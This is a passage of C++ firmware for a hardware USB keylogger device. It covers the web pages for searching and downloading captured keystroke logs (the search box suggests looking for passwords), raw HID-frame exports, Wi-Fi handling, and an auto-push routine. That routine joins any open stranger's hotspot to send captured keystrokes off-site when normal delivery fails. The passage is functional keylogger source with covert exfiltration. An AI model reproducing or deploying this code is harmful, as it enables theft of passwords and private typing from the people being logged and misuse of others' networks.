  ctx->total = 0;
  ctx->cachedSlot = -1;
  request->onDisconnect([ctx]() {
    if (ctx->cachedFile) ctx->cachedFile.close();
    delete ctx;
  });
  // Snapshot file sizes before streaming; if rotation happens mid-stream the
  // chunk callback handles missing files gracefully (returns 0 for that slot).
  if (logRotationBusy) {
    request->onDisconnect(nullptr);
    delete ctx;
    request->send(503, "text/plain", "Log rotation in progress, retry shortly");
    return;
  }
  for (int i = 0; i < LOG_SLOT_COUNT; i++) {
    int slot = LOG_SLOT_COUNT - 1 - i;  // oldest first
    char p[SLOT_PATH_SIZE];
    slotPath(slot, p);
    ctx->cumStart[i] = ctx->total;
    ctx->sizes[i] = fileSizeOrZero(p);
    ctx->total += ctx->sizes[i];
  }

  AsyncWebServerResponse* response = request->beginChunkedResponse(
    "text/plain; charset=utf-8",
    [ctx](uint8_t* buf, size_t maxLen, size_t idx) -> size_t {
      if (idx >= ctx->total) {
        if (ctx->cachedFile) ctx->cachedFile.close();
        return 0;
      }
      for (int i = 0; i < LOG_SLOT_COUNT; i++) {
        if (idx < ctx->cumStart[i] + ctx->sizes[i]) {
          int slot = LOG_SLOT_COUNT - 1 - i;
          size_t offset = idx - ctx->cumStart[i];

          if (ctx->cachedSlot != slot) {
            if (ctx->cachedFile) ctx->cachedFile.close();
            char p[SLOT_PATH_SIZE];
            slotPath(slot, p);
            ctx->cachedFile = LittleFS.open(p, "r");
            ctx->cachedSlot = slot;
          }
          if (!ctx->cachedFile) return 0;
          if (!ctx->cachedFile.seek(offset)) return 0;
          size_t remain = ctx->sizes[i] - offset;
          size_t want = (maxLen < remain) ? maxLen : remain;
          size_t n = ctx->cachedFile.read(buf, want);
          // BUG-2 fix: do NOT call sanitizeLogBytes here.  writeAsciiLog()
          // already guarantees the file only contains printable ASCII + \n\t.
          // Calling sanitize with compaction would desync idx from the real
          // file position, causing repeated output of the same region.
          return n;
        }
      }
      return 0;
    });

  if (asDownload) {
    response->addHeader("Content-Disposition", "attachment; filename=keyLog.txt");
  }
  request->send(response);
}

String urlQueryEncode(const String& value) {
  static const char hex[] = "0123456789ABCDEF";
  String out;
  out.reserve(value.length() + 16);
  for (size_t i = 0; i < value.length(); i++) {
    uint8_t c = (uint8_t)value[i];
    if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
        (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.' || c == '~') {
      out += (char)c;
    } else {
      out += '%';
      out += hex[c >> 4];
      out += hex[c & 15];
    }
  }
  return out;
}

void serveLogPage(AsyncWebServerRequest* request) {
  if (logRotationBusy) {
    request->send(503, "text/plain; charset=utf-8", "日志轮转中，请稍后重试");
    return;
  }
  logFile.flush();
  logDirty = false;
  String q = request->hasParam("q") ? request->arg("q") : "";
  String date = request->hasParam("date") ? request->arg("date") : "";
  String boot = request->hasParam("boot") ? request->arg("boot") : "";
  long pageLong = request->hasParam("page") ? request->arg("page").toInt() : 1;
  if (pageLong < 1) pageLong = 1;
  uint32_t page = (uint32_t)pageLong;
  int pageSize = request->hasParam("lines") ? request->arg("lines").toInt() : 50;
  if (pageSize != 25 && pageSize != 50 && pageSize != 100) pageSize = 50;
  int refresh = request->hasParam("refresh") ? request->arg("refresh").toInt() : 0;
  if (refresh != 5 && refresh != 15 && refresh != 30) refresh = 0;

  String base = "/log?q=" + urlQueryEncode(q) + "&date=" + urlQueryEncode(date) +
                "&boot=" + urlQueryEncode(boot) + "&lines=" + String(pageSize) +
                "&refresh=" + String(refresh);
  AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
  response->addHeader("Cache-Control", "no-store");
  printPageStart(response, "display_log");
  if (refresh > 0) {
    response->printf("<meta http-equiv='refresh' content='%d;url=%s'>", refresh, htmlEscape(base + "&page=" + String(page)).c_str());
  }
  response->print("<section class='panel'><h2>筛选与分页</h2><form method='GET' action='/log'><div class='form-grid'>");
  response->print("<div class='field'><label>关键词</label><input type='text' name='q' value='");
  response->print(htmlEscape(q));
  response->print("' placeholder='例如 Ctrl 或密码'></div><div class='field'><label>日期（匹配日志文本）</label><input type='text' name='date' value='");
  response->print(htmlEscape(date));
  response->print("' placeholder='2026-12-18'></div><div class='field'><label>开机批次 / 会话编号</label><input type='text' name='boot' value='");
  response->print(htmlEscape(boot));
  response->print("' placeholder='Boot 或会话编号'></div><div class='field'><label>每页行数</label><select name='lines'>");
  for (int n : {25, 50, 100}) {
    response->printf("<option value='%d'%s>%d</option>", n, n == pageSize ? " selected" : "", n);
  }
  response->print("</select></div><div class='field'><label>自动刷新</label><select name='refresh'>");
  response->printf("<option value='0'%s>关闭</option><option value='5'%s>5 秒</option><option value='15'%s>15 秒</option><option value='30'%s>30 秒</option>",
                   refresh == 0 ? " selected" : "", refresh == 5 ? " selected" : "",
                   refresh == 15 ? " selected" : "", refresh == 30 ? " selected" : "");
  response->print("</select></div></div><div class='button-row' style='margin-top:12px'><button type='submit'>应用筛选</button><a class='button secondary' href='/log'>重置</a></div></form></section>");

  response->print("<section class='panel'><h2>日志内容</h2><div style='overflow-x:auto'><table style='width:100%;border-collapse:collapse;font-size:12px'>");
  String qLower = q; qLower.toLowerCase();
  String dateLower = date; dateLower.toLowerCase();
  String bootLower = boot; bootLower.toLowerCase();
  uint32_t skip = (page - 1) * (uint32_t)pageSize;
  uint32_t matchIndex = 0;
  int shown = 0;
  bool hasMore = false;
  bool stop = false;
  for (int order = 0; order < LOG_SLOT_COUNT && !stop; order++) {
    int slot = LOG_SLOT_COUNT - 1 - order;
    char path[SLOT_PATH_SIZE];
    slotPath(slot, path);
    File file = LittleFS.open(path, "r");
    if (!file) continue;
    uint16_t lineCounter = 0;
    while (file.available() && !stop) {
      if ((++lineCounter & 0x3F) == 0) yield();
      String line = file.readStringUntil('\n');
      if (line.endsWith("\r")) line.remove(line.length() - 1);
      if (line.length() == 0) continue;
      String lower = line; lower.toLowerCase();
      if (qLower.length() > 0 && lower.indexOf(qLower) < 0) continue;
      if (dateLower.length() > 0 && lower.indexOf(dateLower) < 0) continue;
      if (bootLower.length() > 0 && lower.indexOf(bootLower) < 0) continue;
      if (matchIndex++ < skip) continue;
      if (shown >= pageSize) { hasMore = true; break; }
      response->print("<tr><td style='padding:5px;border-bottom:1px solid var(--line);vertical-align:top;color:var(--muted)'>");
      response->print((unsigned long)(matchIndex - 1));
      response->print("</td><td style='padding:5px;border-bottom:1px solid var(--line);white-space:pre-wrap;overflow-wrap:anywhere;font-family:monospace'>");
      response->print(htmlEscape(line));
      response->print("</td></tr>");
      shown++;
    }
    file.close();
    if (hasMore) stop = true;
  }
  response->print("</table></div>");
  if (shown == 0) response->print("<p class='hint'>没有符合筛选条件的日志。</p>");
  response->printf("<p class='hint'>第 %lu 页，本页 %d 行。页码越大，扫描历史日志所需时间越长。</p>", (unsigned long)page, shown);
  response->print("<div class='button-row'>");
  if (page > 1) response->print("<a class='button secondary' href='" + htmlEscape(base + "&page=" + String(page - 1)) + "'>上一页</a>");
  if (hasMore) response->print("<a class='button secondary' href='" + htmlEscape(base + "&page=" + String(page + 1)) + "'>下一页</a>");
  response->print("</div></section>");

  response->print("<section class='panel'><h2>下载与导出</h2><div class='status-list'>");
  response->print("<div class='status-item'><div class='status-label'>全部日志（最旧到最新）</div><div class='status-value'><a href='/log.txt'>TXT</a> · <a href='/logDownload?slot=-1&format=csv'>CSV</a> · <a href='/diag.csv'>最近原始 HID 帧 CSV</a></div></div>");
  for (int slot = 0; slot < LOG_SLOT_COUNT; slot++) {
    char path[SLOT_PATH_SIZE];
    slotPath(slot, path);
    if (!LittleFS.exists(path)) continue;
    response->printf("<div class='status-item'><div class='status-label'>%s（槽位 %d，%s）</div><div class='status-value'><a href='/logDownload?slot=%d&format=txt'>TXT</a> · <a href='/logDownload?slot=%d&format=csv'>CSV</a></div></div>",
                     slot == 0 ? "当前日志" : "历史日志", slot, formatKBytes(fileSizeOrZero(path)).c_str(), slot, slot);
  }
  response->print("</div></section>");

  response->print("<section class='panel'><h2>数据清理</h2><p class='hint'>清空操作不可撤销，建议先下载备份。</p><div class='button-row'><a class='button danger' href='/clearConfirm?target=key'>仅清理键盘日志</a><a class='button danger' href='/clearConfirm?target=led'>仅清理 LED 日志</a><a class='button danger' href='/clearConfirm?target=all'>清理全部日志</a></div></section>");
  response->print("<div class='button-row'><a class='button secondary' href='/' data-i18n='back_index'></a></div>");
  printPageEnd(response);
  request->send(response);
}

bool openNextCsvFile(CsvLogCtx* ctx) {
  if (ctx->file) ctx->file.close();
  while (ctx->orderPos < LOG_SLOT_COUNT) {
    int slot = ctx->requestedSlot >= 0 ? ctx->requestedSlot : LOG_SLOT_COUNT - 1 - ctx->orderPos;
    ctx->orderPos++;
    char path[SLOT_PATH_SIZE];
    slotPath(slot, path);
    ctx->file = LittleFS.open(path, "r");
    if (ctx->file) return true;
    if (ctx->requestedSlot >= 0) break;
  }
  return false;
}

void serveLogDownload(AsyncWebServerRequest* request, int slot, const String& format) {
  if (slot < -1 || slot >= LOG_SLOT_COUNT || logRotationBusy) {
    request->send(400, "text/plain; charset=utf-8", "无效槽位或日志轮转中");
    return;
  }
  logFile.flush();
  logDirty = false;
  if (format != "csv") {
    if (slot < 0) {
      serveCombinedLog(request, true);
      return;
    }
    char path[SLOT_PATH_SIZE];
    slotPath(slot, path);
    if (!LittleFS.exists(path)) {
      request->send(404, "text/plain; charset=utf-8", "日志文件不存在");
      return;
    }
    request->send(LittleFS, path, "text/plain; charset=utf-8", true);
    return;
  }

  CsvLogCtx* ctx = new CsvLogCtx();
  if (!ctx) { request->send(500, "text/plain", "No memory"); return; }
  ctx->requestedSlot = slot;
  ctx->orderPos = 0;
  ctx->lineOpen = false;
  ctx->finished = false;
  ctx->pendingLen = 0;
  ctx->pendingPos = 0;
  memcpy(ctx->pending, "\"text\"\r\n", 8);
  ctx->pendingLen = 8;
  request->onDisconnect([ctx]() {
    if (ctx->file) ctx->file.close();
    delete ctx;
  });
  AsyncWebServerResponse* response = request->beginChunkedResponse(
    "text/csv; charset=utf-8",
    [ctx](uint8_t* buf, size_t maxLen, size_t) -> size_t {
      size_t out = 0;
      auto emitPending = [&]() {
        while (out < maxLen && ctx->pendingPos < ctx->pendingLen) buf[out++] = ctx->pending[ctx->pendingPos++];
        if (ctx->pendingPos >= ctx->pendingLen) { ctx->pendingPos = 0; ctx->pendingLen = 0; }
      };
      while (out < maxLen) {
        emitPending();
        if (out >= maxLen) break;
        if (ctx->finished) break;
        if (!ctx->file) {
          if (!openNextCsvFile(ctx)) {
            if (ctx->lineOpen) {
              buf[out++] = '"';
              ctx->pending[0] = '\r'; ctx->pending[1] = '\n';
              ctx->pendingLen = 2; ctx->pendingPos = 0;
              ctx->lineOpen = false;
            } else {
              ctx->finished = true;
            }
            continue;
          }
        }
        if (!ctx->lineOpen) {
          buf[out++] = '"';
          ctx->lineOpen = true;
          continue;
        }
        int value = ctx->file.read();
        if (value < 0) { ctx->file.close(); continue; }
        char c = (char)value;
        if (c == '\r') continue;
        if (c == '"') {
          buf[out++] = '"';
          ctx->pending[0] = '"'; ctx->pendingLen = 1; ctx->pendingPos = 0;
        } else if (c == '\n') {
          buf[out++] = '"';
          ctx->pending[0] = '\r'; ctx->pending[1] = '\n';
          ctx->pendingLen = 2; ctx->pendingPos = 0;
          ctx->lineOpen = false;
        } else {
          buf[out++] = (uint8_t)c;
        }
      }
      return out;
    });
  char filename[48];
  snprintf(filename, sizeof(filename), "attachment; filename=keyLog.%s.csv", slot < 0 ? "all" : String(slot).c_str());
  response->addHeader("Content-Disposition", filename);
  request->send(response);
}

void serveDiagCsv(AsyncWebServerRequest* request) {
  AsyncResponseStream *response = request->beginResponseStream("text/csv; charset=utf-8");
  response->print("uptime_ms,direction,frame_hex\r\n");
  for (uint8_t n = 0; n < DIAG_FRAME_COUNT; n++) {
    uint8_t idx = (diagFrameHead + DIAG_FRAME_COUNT - 1 - n) % DIAG_FRAME_COUNT;
    const DiagFrame& frame = diagFrames[idx];
    if (frame.len == 0) continue;
    response->printf("%lu,%s,\"", frame.at, frame.downlink ? "downlink" : "uplink");
    for (uint8_t i = 0; i < frame.len; i++) response->printf("%02X%s", frame.data[i], i + 1 == frame.len ? "" : " ");
    response->print("\"\r\n");
  }
  response->addHeader("Content-Disposition", "attachment; filename=recent_hid_frames.csv");
  request->send(response);
}

void sendNoStoreProgmem(AsyncWebServerRequest* request, const String& contentType, PGM_P content) {
  AsyncWebServerResponse* response = request->beginResponse_P(200, contentType, content, templateProcessor);
  response->addHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
  response->addHeader("Pragma", "no-cache");
  request->send(response);
}

void sendNoStoreProgmemGzip(AsyncWebServerRequest* request, const String& contentType, const uint8_t* content, size_t len) {
  AsyncWebServerResponse* response = request->beginResponse_P(200, contentType, content, len);
  response->addHeader("Content-Encoding", "gzip");
  response->addHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
  response->addHeader("Pragma", "no-cache");
  request->send(response);
}

void sendCaptivePortalLanding(AsyncWebServerRequest* request) {
  AsyncResponseStream* response = request->beginResponseStream("text/html; charset=utf-8");
  response->addHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
  response->addHeader("Pragma", "no-cache");
  response->print(F("<!DOCTYPE html><html><head><meta charset='utf-8'>"
                    "<meta name='viewport' content='width=device-width,initial-scale=1'>"
                    "<meta http-equiv='refresh' content='0;url=/'>"
                    "<title>USBKeylogger</title></head><body>"
                    "<p><a href='/'>Open USBKeylogger</a></p>"
                    "</body></html>"));
  request->send(response);
}

void printPageStart(Print* response, const char* titleKey) {
  response->print("<!DOCTYPE html><html><head><meta charset='utf-8'><script src='/common.js?v=ui11'></script></head><body><main class='page'><header class='topbar'><div class='title-line'><div><a href='https://github.com/Push3AX/USBKeylogger' style='text-decoration:none;color:inherit'><p class='kicker'>ANT Project</p><h1 data-i18n='");
  response->print(titleKey);
  response->print("'></h1></a></div><span class='badge'>v");
  response->print(Version);
  response->print("</span></div></header>");
}

void printPageEnd(Print* response) {
  response->print("</main></body></html>");
}

void sendMessagePage(AsyncWebServerRequest* request, const char* titleKey, const char* messageKey,
                     const char* primaryKey, const char* primaryUrl,
                     const char* secondaryKey = nullptr, const char* secondaryUrl = nullptr) {
  AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
  printPageStart(response, titleKey);
  response->print("<section class='panel'><p data-i18n='");
  response->print(messageKey);
  response->print("'></p><div class='button-row'><button type='button' onclick=\"location.href='");
  response->print(primaryUrl);
  response->print("'\" data-i18n='");
  response->print(primaryKey);
  response->print("'></button>");
  if (secondaryKey && secondaryUrl) {
    response->print("<button class='secondary' type='button' onclick=\"location.href='");
    response->print(secondaryUrl);
    response->print("'\" data-i18n='");
    response->print(secondaryKey);
    response->print("'></button>");
  }
  response->print("</div></section>");
  printPageEnd(response);
  request->send(response);
}

void resetRuntimePushState() {
  pushSlot = 0;
  pushOffset = 0;
  pushPending = true;
  nextPushAttemptAt = 0;
  pushFailureCount = 0;
  pushLastResult = "等待中";
  pushLastHttpCode = 0;
  pushLastFailureReason = "";
  pushLastWifiSSID = "";
  pushLastDeliveryOK = false;
  if (LittleFS.exists(pushStatePath)) LittleFS.remove(pushStatePath);
}

void updateHealthAlerts() {
  static unsigned long lastCheckAt = 0;
  unsigned long now = millis();
  if (lastCheckAt != 0 && now - lastCheckAt < 10000UL) return;
  lastCheckAt = now;
  const uint8_t ALERT_STORAGE = 1;
  const uint8_t ALERT_SERIAL = 2;
  const uint8_t ALERT_WIFI = 4;

  LittleFS.info(fsInfo);
  size_t freeBytes = fsInfo.totalBytes > fsInfo.usedBytes ? fsInfo.totalBytes - fsInfo.usedBytes : 0;
  if (freeBytes < minReservedBytes) healthActiveMask |= ALERT_STORAGE;
  else healthActiveMask &= ~ALERT_STORAGE;

  if (STA_configured && WiFi.status() != WL_CONNECTED && probePhase == PROBE_IDLE) {
    if (wifiOfflineSince == 0) wifiOfflineSince = now;
    if (now - wifiOfflineSince >= 300000UL) healthActiveMask |= ALERT_WIFI;
  } else {
    wifiOfflineSince = 0;
    healthActiveMask &= ~ALERT_WIFI;
  }

  uint32_t serialErrors = parserMain.droppedHidFrames + parserMain.droppedChecksumFrames;
  uint32_t ledErrors = 0;
#if LED_RX_ENABLE
  ledErrors = ledRxCrcErr + ledRxLenErr + ledRxJamErr + ledRxTimeouts;
#endif
  if (healthWindowAt == 0 || now - healthWindowAt >= 60000UL) {
    if (healthWindowAt != 0) {
      uint32_t serialDelta = serialErrors - healthBaseSerialErrors;
      uint32_t ledDelta = ledErrors - healthBaseLedErrors;
      if (serialDelta >= 10 || ledDelta >= 20) healthActiveMask |= ALERT_SERIAL;
      else healthActiveMask &= ~ALERT_SERIAL;
    }
    healthBaseSerialErrors = serialErrors;
    healthBaseLedErrors = ledErrors;
    healthWindowAt = now;
  }

  healthAlertText = "";
  if (healthActiveMask & ALERT_STORAGE) healthAlertText += "存储空间不足；";
  if (healthActiveMask & ALERT_SERIAL) healthAlertText += "近一分钟串口/解码错误突增；";
  if (healthActiveMask & ALERT_WIFI) healthAlertText += "STA Wi-Fi 已离线超过 5 分钟；";
  if (healthAlertText.length() == 0) healthAlertText = "无";

  uint8_t newAlerts = healthActiveMask & ~healthNotifiedMask;
  if (newAlerts) {
    String message = "USBKeylogger 告警: ";
    if (newAlerts & ALERT_STORAGE) message += "存储空间不足 ";
    if (newAlerts & ALERT_SERIAL) message += "串口/解码错误突增 ";
    if (newAlerts & ALERT_WIFI) message += "Wi-Fi 离线超过5分钟";
    if (healthAlertPushText.length() + message.length() + 1 <= 1024) {
      if (healthAlertPushText.length() > 0) healthAlertPushText += "\n";
      healthAlertPushText += message;
      healthAlertPushPending = true;
    }
    BOOT_LOG("[HEALTH] %s", message.c_str());
  }
  healthNotifiedMask = healthActiveMask;
}

bool staSlotConfigured(uint8_t slot) {
  if (slot == 0) return cfg.STA_SSID.length() > 0 && cfg.STA_SSID != STA_SSID_DEFAULT;
  if (slot == 1) return cfg.STA_SSID_2.length() > 0;
  return slot == 2 && cfg.STA_SSID_3.length() > 0;
}

String staSlotSSID(uint8_t slot) {
  if (slot == 0) return cfg.STA_SSID;
  if (slot == 1) return cfg.STA_SSID_2;
  return cfg.STA_SSID_3;
}

String staSlotPassword(uint8_t slot) {
  if (slot == 0) return cfg.STA_password;
  if (slot == 1) return cfg.STA_password_2;
  return cfg.STA_password_3;
}

bool anyStaConfigured() {
  return staSlotConfigured(0) || staSlotConfigured(1) || staSlotConfigured(2);
}

uint8_t nextStaSlot(uint8_t current) {
  for (uint8_t step = 1; step <= 3; step++) {
    uint8_t candidate = (current + step) % 3;
    if (staSlotConfigured(candidate)) return candidate;
  }
  return current;
}

bool configureStaAddress() {
  if (cfg.sta_dhcp == "1") return WiFi.config(0U, 0U, 0U);
  IPAddress ip, gateway, mask, dns;
  if (!ip.fromString(cfg.sta_ip) || !gateway.fromString(cfg.sta_gateway) ||
      !mask.fromString(cfg.sta_subnet)) return false;
  if (cfg.sta_dns.length() > 0 && !dns.fromString(cfg.sta_dns)) return false;
  return WiFi.config(ip, gateway, mask, cfg.sta_dns.length() > 0 ? dns : gateway);
}

bool connectStaSlot(uint8_t slot) {
  if (!staSlotConfigured(slot)) return false;
  WiFi.disconnect(false);
  if (!configureStaAddress()) {
    wifiStatusDetail = "静态 IP 配置无效，请修改设置";
    return false;
  }
  activeStaSlot = slot;
  wifiReconnectSlot = slot;
  String ssid = staSlotSSID(slot);
  String password = staSlotPassword(slot);
  WiFi.begin(ssid.c_str(), password.c_str());
  wifiStatusDetail = "正在连接优先级 " + String(slot + 1) + "：" + ssid;
  return true;
}

String wifiStatusText(wl_status_t status) {
  switch (status) {
    case WL_CONNECTED: return "已连接";
    case WL_NO_SSID_AVAIL: return "找不到指定 SSID";
    case WL_WRONG_PASSWORD: return "密码错误";
    case WL_CONNECT_FAILED: return "连接失败（密码错误或路由器拒绝）";
    case WL_CONNECTION_LOST: return "连接中断";
    case WL_DISCONNECTED: return "已断开";
    case WL_IDLE_STATUS: return "等待连接";
    default: return "未知状态 " + String((int)status);
  }
}

void processWifiTasks() {
  unsigned long now = millis();
  wl_status_t currentStatus = WiFi.status();
  if (currentStatus != lastWifiStatus) {
    lastWifiStatus = currentStatus;
    wifiStatusDetail = wifiStatusText(currentStatus);
    if (currentStatus == WL_CONNECTED && wifiTestPhase != WIFI_TEST_CONNECTING) {
      for (uint8_t slot = 0; slot < 3; slot++) {
        if (staSlotConfigured(slot) && WiFi.SSID() == staSlotSSID(slot)) activeStaSlot = slot;
      }
      wifiReconnectSlot = activeStaSlot;
      wifiStatusDetail = "已连接 " + WiFi.SSID() + "，IP " + WiFi.localIP().toString() +
                         "，RSSI " + String(WiFi.RSSI()) + " dBm";
    }
  }

  if (wifiTestPhase == WIFI_TEST_START && probePhase == PROBE_IDLE) {
    WiFi.scanDelete();
    wifiScanState = 0;
    WiFi.disconnect(false);
    if (cfg.sta_dhcp == "1") WiFi.config(0U, 0U, 0U);
    WiFi.begin(wifiTestSSID.c_str(), wifiTestPassword.c_str());
    wifiTestStartedAt = now;
    wifiTestResult = WL_IDLE_STATUS;
    wifiTestIP = "";
    wifiTestRSSI = 0;
    wifiTestPhase = WIFI_TEST_CONNECTING;
  } else if (wifiTestPhase == WIFI_TEST_CONNECTING) {
    wl_status_t status = WiFi.status();
    bool timeout = now - wifiTestStartedAt >= 15000UL;
    if (status == WL_CONNECTED || status == WL_NO_SSID_AVAIL ||
        status == WL_WRONG_PASSWORD || status == WL_CONNECT_FAILED || timeout) {
      wifiTestResult = timeout && status != WL_CONNECTED ? WL_DISCONNECTED : status;
      if (status == WL_CONNECTED) {
        wifiTestIP = WiFi.localIP().toString();
        wifiTestRSSI = WiFi.RSSI();
      }
      wifiTestPhase = WIFI_TEST_DONE;
      WiFi.disconnect(false);
      connectStaSlot(activeStaSlot);
    }
  }

  static unsigned long scanStartedAt = 0;
  if (wifiScanState == 1 && wifiTestPhase != WIFI_TEST_START &&
      wifiTestPhase != WIFI_TEST_CONNECTING && probePhase == PROBE_IDLE) {
    WiFi.scanDelete();
    WiFi.scanNetworks(true, true);
    scanStartedAt = now;
    wifiScanState = 3;
  } else if (wifiScanState == 3) {
    int result = WiFi.scanComplete();
    if (result >= 0) {
      wifiScanState = 2;
    } else if (result != WIFI_SCAN_RUNNING || now - scanStartedAt > 15000UL) {
      WiFi.scanDelete();
      wifiScanState = 2;
    }
  }
}

void startWiFi(){
  WiFi.mode(WIFI_AP_STA);
  WiFi.hostname("USBKeylogger");
  WiFi.setAutoReconnect(false);
  WiFi.softAPConfig(IPAddr, IPAddr, subnet);
  int channel = atoi(cfg.AP_channel.c_str());
  if (channel < 1 || channel > 13) channel = 2;
  WiFi.softAP(cfg.AP_SSID.c_str(), cfg.AP_password.c_str(), channel, cfg.AP_hidssid.toInt());
  for (uint8_t slot = 0; slot < 3; slot++) {
    if (staSlotConfigured(slot)) { connectStaSlot(slot); break; }
  }
}

// OTA is intentionally limited to the authenticated web upload endpoint.
// The independent ArduinoOTA listener is not started, so it cannot bypass login.

// ── Open-WiFi Auto-Push ───────────────────────────────────────────────────
// When enabled (cfg.wifi_probe == "1") and the configured push delivery has
// not succeeded, the device scans for open (unencrypted) hotspots sorted by
// RSSI and tries each one in turn: connect → push all pending log data →
// disconnect → restore original STA.
//
// All blocking I/O (WiFi.begin, pushOneChunk) happens inside loop() via
// runOpenWifiProbe() — NEVER inside an AsyncWebServer callback.
// ─────────────────────────────────────────────────────────────────────────

static String loadProbeSavedSSID() {
  if (!LittleFS.exists(probeSavedPath)) return "";
  File f = LittleFS.open(probeSavedPath, "r");
  if (!f) return "";
  String s = f.readString();
  f.close();
  s.trim();
  return s;
}

static void saveProbeSavedSSID(const String& ssid) {
  File f = LittleFS.open(probeSavedPath, "w");
  if (f) { f.print(ssid); f.close(); }
}

static void clearProbeSavedSSID() {
  if (LittleFS.exists(probeSavedPath)) LittleFS.remove(probeSavedPath);
}

// Restore STA and mark probe cycle as finished.
static void probeAbort(unsigned long now) {
  WiFi.scanDelete();
  WiFi.disconnect(false);
  probePhase  = PROBE_IDLE;
  probeLastAt = now;
  if (STA_configured) connectStaSlot(activeStaSlot);
}

// Attempt NTP sync while probe connection is still active (up to 5 seconds).
static void probeAttemptNTP() {
  if (ntpSynced) return;
  if (!ntpConfigured) {
    configTime(0, 0, cfg.ntp_server.c_str(), "time.nist.gov", "time.cloudflare.com");
    ntpConfigured = true;
  }
  for (int i = 0; i < 50; i++) {
    processSerialBytes();
    delay(100);
    time_t now = time(nullptr);
    if (now > 1577836800UL) {
      time_t local = now + tzOffsetSeconds();
      struct tm t;
      gmtime_r(&local, &t);
      char tz[16];
      tzLabel(tz, sizeof(tz));
      char buf[64];
      snprintf(buf, sizeof(buf),
               "== NTP: %04d-%02d-%02d %02d:%02d:%02d %s ==\n",
               t.tm_year + 1900, t.tm_mon + 1, t.tm_mday,
               t.tm_hour, t.tm_min, t.tm_sec, tz);
      writeAsciiLog(buf);
      logDirty = true;
      ntpSynced = true;
      return;
    }
  }
}

// Push all pending data through the current connection.
// Returns true on success (PUSH_DONE), false on error.
static bool probePushAll() {
  while (true) {
    PushResult r = pushOneChunk();
    processSerialBytes();
    yield();
    if (r == PUSH_DONE) { lastScheduledPushAt = millis(); return true; }
    if (r == PUSH_ERROR) return false;
  }
}

// Start connecting to the next open (no-password) network in the scan list.
// Returns true if a connection attempt was started, false if list exhausted.
static bool probeConnectNext(unsigned long now) {
  while (probeNetIdx < probeNetCount) {
    int i = probeNetIdx++;
    if (WiFi.encryptionType(i) != ENC_TYPE_NONE) continue;  // skip secured
    String ssid = WiFi.SSID(i);
    if (ssid.length() == 0) continue;                        // skip hidden
    bool known = false;
    for (uint8_t slot = 0; slot < 3; slot++) {
      if (staSlotConfigured(slot) && ssid == staSlotSSID(slot)) known = true;
    }
    if (known) continue;
    WiFi.config(0U, 0U, 0U);
    WiFi.begin(ssid.c_str());
    probePhase   = PROBE_CONNECTING;
    probePhaseAt = now;
    return true;
  }
  return false;
}

void runOpenWifiProbe() {
  // Abort any in-progress probe if the feature is disabled
  if (cfg.wifi_probe != "1" || !push_configured) {
    if (probePhase != PROBE_IDLE) probeAbort(millis());
    return;
  }
  // Defer probe while a manual push-test is pending
  if (pushTestPending) return;

  unsigned long now = millis();

  // ── IDLE: decide whether to start a new probe cycle ──────────────────
  if (probePhase == PROBE_IDLE) {
    if (!pushPending || pushLastDeliveryOK) return;          // nothing to push / STA works
    { static bool probeInitDone = false;
      if (STA_configured && !probeInitDone) {
        if (now < PROBE_INIT_MS) return;
        probeInitDone = true;
      }
    }
    if (probeLastAt != 0 && now - probeLastAt < PROBE_RETRY_MS) return; // cool-down
    // Try previously saved hotspot first (skip scan if available)
    String saved = loadProbeSavedSSID();
    bool savedIsKnown = false;
    for (uint8_t slot = 0; slot < 3; slot++) {
      if (staSlotConfigured(slot) && saved == staSlotSSID(slot)) savedIsKnown = true;
    }
    if (saved.length() > 0 && !savedIsKnown) {
      WiFi.disconnect(false);
      WiFi.config(0U, 0U, 0U);
      WiFi.begin(saved.c_str());
      probePhase   = PROBE_SAVED_TRY;
      probePhaseAt = now;
      return;
    }
    // No saved hotspot — go straight to scan
    WiFi.disconnect(false);
    WiFi.scanNetworks(/*async=*/true);
    probePhase    = PROBE_SCANNING;
    probePhaseAt  = now;
    probeNetIdx   = 0;
    probeNetCount = 0;
    return;
  }

  // ── SAVED_TRY: try the previously successful hotspot ────────────────
  if (probePhase == PROBE_SAVED_TRY) {
    if (WiFi.status() == WL_CONNECTED) {
      if (probePushAll()) {
        writeAsciiLog(("== Probe: push via " + WiFi.SSID() + " ==\n").c_str());
        logDirty = true;
        probeAttemptNTP();
        probeAbort(now);
        return;
      }
      // Push failed on saved hotspot — clear it and fall through to scan
      clearProbeSavedSSID();
      probeAbort(now);
      return;
    }
    if (now - probePhaseAt < PROBE_CONN_MS) return;          // still connecting
    // Saved hotspot not available — clear it and fall through to full scan
    clearProbeSavedSSID();
    WiFi.disconnect(false);
    WiFi.scanNetworks(/*async=*/true);
    probePhase    = PROBE_SCANNING;
    probePhaseAt  = now;
    probeNetIdx   = 0;
    probeNetCount = 0;
    return;
  }

  // ── SCANNING: wait for scan results ──────────────────────────────────
  if (probePhase == PROBE_SCANNING) {
    if (now - probePhaseAt > PROBE_SCAN_MS) { probeAbort(now); return; } // scan timeout
    int n = WiFi.scanComplete();
    if (n == WIFI_SCAN_RUNNING) return;                      // still scanning
    probeNetCount = (n > 0) ? n : 0;
    probeNetIdx   = 0;
    if (!probeConnectNext(now)) probeAbort(now);             // no open networks found
    return;
  }

  // ── CONNECTING: wait for association, then push all pending data ──────
  if (probePhase == PROBE_CONNECTING) {
    if (WiFi.status() == WL_CONNECTED) {
      if (probePushAll()) {
        String ssid = WiFi.SSID();
        saveProbeSavedSSID(ssid);
        writeAsciiLog(("== Probe: push via " + ssid + " ==\n").c_str());
        logDirty = true;
        probeAttemptNTP();
      }
      probeAbort(now);
      return;
    }
    if (now - probePhaseAt < PROBE_CONN_MS) return;          // still connecting
    // Connect timeout → try next open network
    WiFi.disconnect(false);
    if (!probeConnectNext(now)) probeAbort(now);
  }
}

bool secureTextEquals(const String& a, const String& b) {
  size_t maxLen = a.length() > b.length() ? a.length() : b.length();
  uint8_t diff = (uint8_t)(a.length() ^ b.length());
  for (size_t i = 0; i < maxLen; i++) {
    char ac = i < a.length() ? a[i] : 0;
    char bc = i < b.length() ? b[i] : 0;
    diff |= (uint8_t)(ac ^ bc);
  }
  return diff == 0;
}

String requestCookie(AsyncWebServerRequest* request, const char* name) {
  if (!request->hasHeader("Cookie")) return "";
